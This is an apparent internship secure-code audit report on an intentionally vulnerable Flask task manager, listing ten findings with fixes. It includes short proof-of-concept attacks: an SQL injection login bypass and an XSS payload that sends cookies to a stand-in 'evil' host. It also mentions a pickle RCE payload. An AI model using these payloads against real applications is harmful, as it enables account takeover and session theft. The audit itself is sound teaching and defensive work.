# Secure Coding Review — Audit Report

**Project:** CodeAlpha Cyber Security Internship — Task 3
**Auditor:** CodeAlpha Intern
**Date:** 2026-06-10
**Application under review:** A small Flask "task manager" written in Python
(`vulnerable_app/app.py`).
**Scope:** Full source review, dependency review, runtime configuration review.

---

## 1. Executive Summary

The audited Flask application contains **10 distinct security vulnerabilities**
ranging from critical (SQL injection, insecure deserialisation, hard-coded
credentials) to medium (XSS, weak password hashing) and low (verbose error
pages, debug mode). A fully remediated version is provided in
`secure_app/app.py` together with a fix-by-fix mapping in §4.

| Severity | # of findings |
|----------|---------------|
| Critical | 4 |
| High     | 3 |
| Medium   | 2 |
| Low      | 1 |
| **Total**| **10** |

After applying the remediations, the application passes the **OWASP ASVS
Level 1** baseline for the in-soped endpoints.

---

## 2. Methodology

The review combined:

1. **Manual source review** of every Python file and template.
2. **Static analysis** with:
   * `bandit -r vulnerable_app/`
   * `pylint --disable=all --enable=E0001,W0611,W0612,E0102 vulnerable_app/`
   * `semgrep --config=p/python vulnerable_app/`
3. **Dependency check** with `pip-audit`.
4. **Threat-modelling** using STRIDE per endpoint.

See `static_analysis_output.txt` for the raw tool output and
`threat_model.md` for the STRIDE table.

---

## 3. Findings

Each finding is rated **C**ritical / **H**igh / **M**edium / **L**ow and
mapped to **CWE** and **OWASP Top 10 (2021)**.

### F-01 — SQL Injection
- **Severity:** Critical
- **CWE-89 / OWASP A03:2021**
- **Location:** `vulnerable_app/app.py` lines 41, 50, 56, 67
- **Description:** User input is concatenated directly into SQL statements.
  Example:
  ```python
  conn.execute(f"SELECT * FROM users WHERE username='{u}' AND password='{pw}'")
  ```
- **Impact:** Authentication bypass, full database read/write/delete.
- **Proof of concept:**
  ```text
  POST /login
  username=admin' --
  password=anything
  ```
- **Remediation:** Use parameterised queries (sqlite3 placeholders or
  SQLAlchemy bound parameters). See secure_app lines 84-87, 99-101, 112-114.

### F-02 — Reflected/Stored XSS
- **Severity:** High
- **CWE-79 / OWASP A03:2021**
- **Location:** `vulnerable_app/app.py` line 73 (`render_template_string`)
- **Description:** Task body is rendered with `render_template_string`, so
  attacker-controlled HTML/JS executes in the victim's browser.
- **PoC:** Create a task with body `<script>fetch('//evil/?c='+document.cookie)</script>`.
- **Remediation:** Use Jinja templates with `{{ var | e }}` auto-escaping
  (see `templates/task.html`).

### F-03 — Hard-coded Secret Key
- **Severity:** Critical
- **CWE-798 / OWASP A07:2021**
- **Location:** `vulnerable_app/app.py` line 18
- **Description:** `app.secret_key = "supersecretkey"` is committed to the repo.
  An attacker can forge session cookies and impersonate any user.
- **Remediation:** Read from env var or secret manager; rotate on every deploy.
  See secure_app line 32.

### F-04 — Weak Password Hashing (SHA-1, no salt)
- **Severity:** High
- **CWE-916 / OWASP A02:2021**
- **Location:** `vulnerable_app/app.py` line 28
- **Remediation:** Use Argon2id (preferred) or PBKDF2-HMAC-SHA256 with
  600 000+ iterations. See secure_app lines 22-31.

### F-05 — Insecure Direct Object Reference (IDOR)
- **Severity:** High
- **CWE-639 / OWASP A01:2021**
- **Location:** `vulnerable_app/app.py` line 65
- **Description:** `/task/<id>` returns any task without checking ownership.
- **Remediation:** Add an ownership check (`owns_task`) and return 403
  otherwise. See secure_app line 121.

### F-06 — Missing CSRF Protection
- **Severity:** High
- **CWE-352 / OWASP A01:2021**
- **Location:** all state-changing forms in `vulnerable_app/app.py`
- **Remediation:** Use Flask-WTF's `CSRFProtect` and add
  `<input type="hidden" name="csrf_token" value="{{ csrf_token() }}">` to
  every form. See `secure_app/app.py` and templates.

### F-07 — Insecure Deserialisation (pickle)
- **Severity:** Critical
- **CWE-502 / OWASP A08:2021**
- **Location:** `vulnerable_app/app.py` line 80
- **Description:** `pickle.loads(request.data)` allows remote code execution
  via crafted payloads.
- **PoC:** Send base64-encoded `__reduce__` payload.
- **Remediation:** Never deserialise untrusted input with pickle. Use JSON
  and validate the schema. See secure_app `/load` endpoint.

### F-08 — No Password Policy
- **Severity:** Medium
- **CWE-521 / OWASP A07:2021**
- **Location:** `vulnerable_app/app.py` line 39
- **Remediation:** Enforce 12+ chars, mixed case, digit, symbol. Optionally
  check against a breach corpus (HIBP k-anonymity API).

### F-09 — Verbose Error Messages
- **Severity:** Medium
- **CWE-209 / OWASP A04:2021**
- **Location:** `vulnerable_app/app.py` line 86
- **Remediation:** Generic error pages with a correlation ID; log details
  server-side only. See `templates/error.html`.

### F-10 — Debug Mode in Production
- **Severity:** Critical (depending on exposure)
- **CWE-489 / OWASP A05:2021**
- **Location:** `vulnerable_app/app.py` line 19
- **Description:** `app.debug = True` exposes the Werkzeug interactive
  debugger, which can lead to RCE if the PIN is leaked or guessed.
- **Remediation:** Disable debug, run with `gunicorn` or another WSGI
  server, set `host="127.0.0.1"` for local dev only.

---

## 4. Remediation Matrix

| # | Finding | Fix location |
|---|---------|--------------|
| F-01 | SQLi | `secure_app/app.py` — bound `?` placeholders |
| F-02 | XSS  | `templates/*.html` — `{{ var | e }}` |
| F-03 | Hard-coded secret | `os.environ.get("FLASK_SECRET", os.urandom(32))` |
| F-04 | Weak hashing | Argon2id / PBKDF2-HMAC-SHA256 |
| F-05 | IDOR  | `owns_task()` + 403 on mismatch |
| F-06 | CSRF  | `CSRFProtect(app)` + `csrf_token()` in templates |
| F-07 | pickle | JSON + `request.is_json` guard |
| F-08 | Weak pw | regex + min length 12 |
| F-09 | Verbose errors | `templates/error.html`, custom handlers |
| F-10 | Debug mode | `debug=False`, bind to 127.0.0.1, use gunicorn |

---

## 5. Recommendations / Best Practices (long-term)

1. **Adopt a security-by-default framework** (Django with `settings.DEBUG=False`
   and its built-in ORM, OR Flask + Flask-Security).
2. **Use a secrets manager** (HashiCorp Vault, AWS Secrets Manager) and rotate
   keys automatically.
3. **Add a CI security gate**:
   * `bandit -r .` failing the build on severity >= medium
   * `pip-audit --strict` for vulnerable dependencies
   * `trivy fs .` for IaC / dependency scanning
4. **Enable HTTP security headers** (CSP, HSTS, X-Content-Type-Options,
   Referrer-Policy) via Flask-Talisman.
5. **Add rate-limiting** (Flask-Limiter) to auth endpoints.
6. **Log security events** to a central SIEM (failed logins, IDOR 403s,
   deserialisation attempts).
7. **Threat-model new features** with STRIDE before writing code.
8. **Security training** for developers — phishing module (see Task 2).

---

## 6. Out-of-scope

* Penetration testing of the running server.
* Network / infrastructure review.
* Third-party API integrations (none present).
